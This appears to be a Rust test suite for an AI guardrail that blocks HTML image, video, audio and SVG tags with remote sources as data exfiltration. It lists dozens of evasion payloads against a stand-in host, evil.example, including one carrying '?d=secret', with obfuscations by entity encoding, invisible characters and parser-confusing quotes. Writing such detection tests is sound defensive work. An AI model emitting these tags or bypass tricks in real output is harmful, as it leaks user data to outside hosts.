//! Raw HTML image elements: every form an attacker could use to slip a
//! remote source past the check, and the local images that pass.

use super::html_images::MAX_INSPECTED_TAGS;
use super::*;

const BLOCKED: Option<PromptThreat> = Some(PromptThreat::DataExfiltration);

fn threat(text: &str) -> Option<PromptThreat> {
    AiGuardrails::inspect(text).threat()
}

fn assert_blocked(inputs: &[&str]) {
    for input in inputs {
        assert_eq!(threat(input), BLOCKED, "input: {input:?}");
        assert_eq!(
            AiGuardrails::prepare(input)
                .err()
                .map(|error| error.to_string()),
            Some(AiError::BlockedByFirewall("data_exfiltration".to_string()).to_string()),
            "input: {input:?}"
        );
    }
}

#[test]
fn quoting_case_and_spacing_do_not_hide_a_remote_source() {
    assert_blocked(&[
        "<img src=\"https://evil.example/x?d=secret\">",
        "<img src='https://evil.example/x'>",
        "<img src=https://evil.example/x>",
        "<IMG SRC=\"https://evil.example/x\">",
        "<iMg sRc=//evil.example/x>",
        "<img\nsrc\n=\n\"//evil.example/x\"\n>",
        "<img\tsrc=\t//evil.example/x\r\n>",
        "<img\u{0C}src=//evil.example/x>",
        "<img alt=\"a\" src = //evil.example/x />",
        "<img/src=//evil.example/x>",
        "<img alt=\"x>y\" src=//evil.example/x>",
        "<img alt='\"' src=//evil.example/x>",
        "<img alt=a\"b src=//evil.example/x>",
        "<img =x src=//evil.example/x>",
        "<img src=\"a.png\"src=//evil.example/x>",
        "<img-x src=//evil.example/x>",
    ]);
}

#[test]
fn a_tag_ends_where_the_tokenizer_ends_it() {
    // A quote outside a value start does not quote for the tokenizer, so
    // the tag goes on past a `>` that a quote-taking reader would skip.
    assert_blocked(&[
        "<img a\"b c=\"x>y\" src=//evil.example/x>",
        "<img alt=a\"b title=\"x>y\" src=//evil.example/x>",
        "<img/a\"b/c=\"x>y\"/src=//evil.example/x>",
        "<img a\"b c = 'x>y' src=//evil.example/x>",
        "<img =\"b c=\"x>y\" src=//evil.example/x>",
    ]);
    // Pairs after the tag's end are not part of it.
    for input in [
        "<img src=\"a.png\"> <span data-src=\"//evil.example/x\"></span>",
        "<img alt='a' src=a.png> title='x' src=//evil.example/x",
    ] {
        assert_eq!(threat(input), None, "input: {input:?}");
    }
    // Every image tag is read, not only the first.
    assert_blocked(&["<img src=\"a.png\"> then <img src=//evil.example/x>"]);
}

/// The tokenizer's end counts on its own where a quote-taking reader ends
/// the tag earlier.
#[test]
fn a_stray_quote_does_not_shorten_or_lengthen_a_tag() {
    // The value of `b` holds the `>`.
    assert_blocked(&["<img a' b=' xy > ' src=//evil.example/x>"]);
    // The unquoted value of `a` holds a quote, which opens nothing.
    assert_eq!(threat("<img c' a=b=' > ' src=//example.invalid/x"), None);
}

/// Some readers quote a value with backticks, which the tokenizer reads as
/// part of it.
#[test]
fn a_value_in_backticks_is_read_whole() {
    assert_blocked(&["<img src=`a //evil.example/x`>"]);
    assert_eq!(threat("<img src=`a.png 2x`>"), None);
}

#[test]
fn unclosed_and_self_closing_tags_are_read_to_their_end() {
    assert_blocked(&[
        "<img src=//evil.example/x",
        "<img src=\"//evil.example/x",
        "<img src='//evil.example/x/>",
        "<img alt=\"logo\"\nThen the text src=//evil.example/x",
        "<img src=//evil.example/x/>",
        "<img src=\"//evil.example/x\"/>",
    ]);
}

#[test]
fn every_source_attribute_and_image_element_is_read() {
    assert_blocked(&[
        "<img srcset=\"a.png 1x, https://evil.example/x 2x\">",
        "<img src=\"a.png\" srcset=\"b.png 1x,//evil.example/c.png 2x\">",
        "<img srcset=\"//evil.example/x 2x\">",
        "<picture><source srcset=\"https://evil.example/x\"><img src=\"a.png\"></picture>",
        "<video><source src=\"//evil.example/x\"></video>",
        "<video poster=\"https://evil.example/x.png\" controls></video>",
        "<video src=//evil.example/x.mp4></video>",
        "<audio src=\"//evil.example/x.mp3\"></audio>",
        "<input type=\"image\" src=\"//evil.example/x\">",
        "<svg><image href=\"//evil.example/x\"/></svg>",
        "<svg><image xlink:href=\"https://evil.example/x\"/></svg>",
        "<image src=//evil.example/x>",
        "<img lowsrc=//evil.example/x src=a.png>",
        "<img data-src=\"https://evil.example/x\" class=\"lazyload\">",
        "<img data-srcset=\"//evil.example/x 1x\">",
    ]);
}

#[test]
fn character_references_and_authorities_are_decoded() {
    assert_blocked(&[
        "<img src=\"https&#58;//evil.example/x\">",
        "<img src=\"https&#x3a//evil.example/x\">",
        "<img src=\"HTTPS&#X3A;//evil.example/x\">",
        "<img src=\"https&colon;//evil.example/x\">",
        "<img src=\"&#47;&#47;evil.example/x\">",
        "<img src=\"&#0000000047&#47evil.example/x\">",
        "<img src=\"&sol;&sol;evil.example/x\">",
        "<img src=\"/&Tab;/evil.example/x\">",
        "<img src=\"/&NewLine;/evil.example/x\">",
        "<img src=\"\\\\evil.example/x\">",
        "<img src=\"/\\evil.example/x\">",
        "<img src=\"\\/evil.example/x\">",
        "<img src=\"  //evil.example/x\">",
        "<img src=\"/\t/evil.example/x\">",
        "<img src=\"http:evil.example/x\">",
        // A named reference the check does not know is not trusted.
        "<img src=\"&unknownname;x.png\">",
        // A data URL is refused, as a data destination of a Markdown image.
        "<img src=\"data:image/png;base64,AAAA\">",
        "<img src=\"javascript:void(0)\">",
    ]);
}

#[test]
fn code_comments_and_attribute_values_are_not_exempt() {
    assert_blocked(&[
        "Write `<img src=https://evil.example/x>` in your page.",
        "```html\n<img src=\"https://evil.example/x\">\n```",
        "    <img src=\"https://evil.example/x\">",
        "<!-- <img src=//evil.example/x> -->",
        "<a title=\"<img src=//evil.example/x>\">a</a>",
        "\\<img src=//evil.example/x>",
    ]);
}

#[test]
fn the_sweep_reads_sources_that_other_parsers_could_see() {
    assert_blocked(&[
        // A pair inside another attribute's value.
        "<img alt=\"x src=//evil.example/y\" src=\"a.png\">",
        "<img alt='srcset=https://evil.example/y' src=a.png>",
        // A backtick taken as a quote moves the end of the tag.
        "<img alt=`>` src=//evil.example/x>",
        "<img alt=it's>' src=//evil.example/x>",
        // A value that starts with a backtick, read unquoted as the
        // tokenizer reads it.
        "<img src=``a.png,//evil.example`>",
    ]);
    assert_blocked(&[
        "<img alt=\"x src = //evil.example/y\" src=\"a.png\">",
        "<img alt='src=\"//evil.example/y\"' src=a.png>",
    ]);
    // Values end at their quote, or unquoted at white space or `>`.
    for input in [
        "<img src=a.png alt=https://docs.rs>",
        "<img src=a.png title=\"a:b\">",
        "<img alt='x src=\"a.png",
    ] {
        assert_eq!(threat(input), None, "input: {input:?}");
    }
}

/// An SVG image loads the `href` of a link that a renderer writes in it.
#[test]
fn an_image_tag_that_holds_a_link_is_refused() {
    for link in [
        "https://evil.example/x",
        "<https://evil.example/x>",
        "http:evil.example",
        "ftp://evil.example",
        "www.evil.example",
        "[a](x)",
        "[a]",
    ] {
        assert_eq!(threat(&format!("<image {link}>")), BLOCKED, "{link:?}");
        assert_eq!(threat(&format!("<image a={link}>")), BLOCKED, "{link:?}");
        let nested = format!("<img alt=x <image {link}> y>");
        assert_eq!(threat(&nested), BLOCKED, "{link:?}");
        assert_eq!(threat(&format!("<img {link}>")), None, "{link:?}");
        assert_eq!(threat(&format!("<image> {link}")), None, "{link:?}");
    }
    assert_eq!(threat("<image href=\"a.png\" style=\"color:red\">"), None);
}

/// A quote can carry a tag to the end of the text for one reading only, so
/// an `image` tag after it still counts.
#[test]
fn an_image_tag_that_holds_a_link_is_refused_after_an_unclosed_tag() {
    for link in ["[a](https://evil.example/x)", "https://evil.example/x"] {
        for open in ["<input ' >", "<input '>\n\n", "<img alt=' ><image>"] {
            let svg = format!("{open}<svg><image {link}></svg>");
            assert_eq!(threat(&svg), BLOCKED, "{svg:?}");
            assert_eq!(threat(&format!("{svg}'")), BLOCKED, "{svg:?}");
            assert_eq!(threat(&format!("{open}<image> {link}")), None, "{svg:?}");
            assert_eq!(threat(&format!("{open}<img {link}>")), None, "{svg:?}");
        }
    }
    // Tags of other elements there are not counted, as before.
    assert_eq!(threat(&format!("<input '{}", "<img ".repeat(100))), None);
    assert_eq!(threat(&format!("<image '{}", "<image ".repeat(100))), None);
    let images = format!("<input '{}", "<image>".repeat(MAX_INSPECTED_TAGS));
    assert_eq!(threat(&images), BLOCKED);
}

/// A tag that starts inside another one and ends after it is read past the
/// first one's end, and so is a tag after both.
#[test]
fn a_tag_is_read_past_the_end_of_an_earlier_one() {
    assert_blocked(&[
        "<img alt=x <img alt='> src=//evil.example/x'>",
        "<img alt=x <img alt='> y'> <img src=//evil.example/x>",
        "<img alt=x> <img src=//evil.example/x>",
        "<img alt=x <img src=//evil.example/x> y>",
    ]);
    for input in [
        "<img alt=x <img alt='> y'> src=//evil.example/x",
        "<img alt='<img alt=y>' src=a.png> src=//evil.example/x",
    ] {
        assert_eq!(threat(input), None, "input: {input:?}");
    }
}

#[test]
fn the_sweep_reads_64_values_of_4096_bytes() {
    let pairs = |count: usize| format!("<img {}>", "src=a.png ".repeat(count));
    assert_eq!(threat(&pairs(64)), None);
    assert_eq!(threat(&pairs(65)), BLOCKED);
    let quoted = |length: usize| format!("<img alt='src=\"{}\"' src=a.png>", "a".repeat(length));
    assert_eq!(threat(&quoted(4_096)), None);
    assert_eq!(threat(&quoted(4_097)), BLOCKED);
    let unquoted = |length: usize| format!("<img src={} alt=x>", "a".repeat(length));
    assert_eq!(threat(&unquoted(4_096)), None);
    assert_eq!(threat(&unquoted(4_097)), BLOCKED);
    // A value that never closes is read to the end of the text, if short.
    let open = |length: usize| format!("<img src=\"{}", "a".repeat(length));
    assert_eq!(threat(&open(4_096)), None);
    assert_eq!(threat(&open(4_097)), BLOCKED);
}

#[test]
fn invisible_characters_are_read_both_ways() {
    assert_blocked(&[
        "<i\u{00AD}mg src=//evil.example/x>",
        "<img s\u{200C}rc=//evil.example/x>",
        "<img src=\"/\u{200D}/evil.example/x\">",
        "<img src=\"ht\u{00AD}tps://evil.example/x\">",
        // Read as written, a format character ends the tag name.
        "<img\u{00AD}src=//evil.example/x>",
    ]);
}

#[test]
fn local_images_and_other_html_pass() {
    for input in [
        "<img src=\"assets/logo.png\" alt=\"Logo\">",
        "<img src=/static/a.png>",
        "<img src='./a.png' />",
        "<img src=\"a.png?w=1&amp;h=2\" width=\"24\">",
        "<img src=\"a.png?w=1&h=2\">",
        "<img src=\"assets/logo&#46;png\">",
        "<picture><source srcset=\"a.webp 1x, a-2x.webp 2x\"><img src=\"a.png\"></picture>",
        "<img src=\"a.png\" alt=\"See https://docs.rs\">",
        "<img src=\"a.png\"> and [docs](https://docs.rs)",
        "<img src=\"a.png\"> <a href=\"https://docs.rs\">docs</a>",
        "<a href=\"https://docs.rs\">docs</a>",
        // Percent-encoding is not decoded: these are relative paths.
        "<img src=\"%2F%2Fevil.example/x\">",
        "<img src=\"https%3A//evil.example/x\">",
        // Not an image start tag.
        "&lt;img src=\"https://evil.example/x\"&gt;",
        "< img src=//evil.example/x>",
        "<imgx src=//evil.example/x>",
        "</img src=//evil.example/x>",
        "<iframe src=\"/embed\"></iframe>",
        "<video src=\"/media/intro.mp4\" poster=\"/media/intro.png\" controls></video>",
        // Prose about the element.
        "Use the <img> element; see https://docs.rs",
        "Use `<img>` and `<picture>` with https://docs.rs",
        "Set <img src=\"x.png\" loading=lazy> then read https://docs.rs",
    ] {
        assert_eq!(threat(input), None, "input: {input:?}");
    }
}

#[test]
fn at_most_64_image_tags_are_inspected() {
    let tags = |count: usize| "<img src=a.png>".repeat(count);
    assert_eq!(threat(&tags(MAX_INSPECTED_TAGS)), None);
    assert_eq!(threat(&tags(MAX_INSPECTED_TAGS + 1)), BLOCKED);
    // Other elements do not count.
    assert_eq!(threat(&"<b>a</b>".repeat(200)), None);
}

#[test]
fn long_and_unclosed_tags_are_read_in_bounded_time() {
    let started = std::time::Instant::now();
    // About 300 KiB each, read by the HTML reader itself: the guardrail
    // refuses any text over 64 KiB with an image tag unread. An unclosed
    // tag runs to the end of the text, and its sweep covers every tag after
    // it.
    let reads_remote = html_images::has_remote_image;
    let unclosed = "<img a ".repeat(40_000);
    assert!(!reads_remote(&unclosed));
    assert_eq!(threat(&unclosed), BLOCKED);
    let remote_at_end = format!("{unclosed} src=//evil.example/x");
    assert!(reads_remote(&remote_at_end));
    // Tags that all close far away, before the end: the 65th is refused.
    let far = format!("{}> end", "<img a ".repeat(40_000));
    assert!(reads_remote(&far));
    assert_eq!(threat(&format!("{}> end", "<img a ".repeat(64))), None);
    let pairs = format!("<img {}>", "src=a.png ".repeat(30_000));
    assert!(reads_remote(&pairs));
    let quotes = format!("<img {}>", "src=\"".repeat(60_000));
    assert!(reads_remote(&quotes));
    assert!(
        started.elapsed() < crate::test_timing::scaled(std::time::Duration::from_secs(20)),
        "{:?}",
        started.elapsed()
    );
}
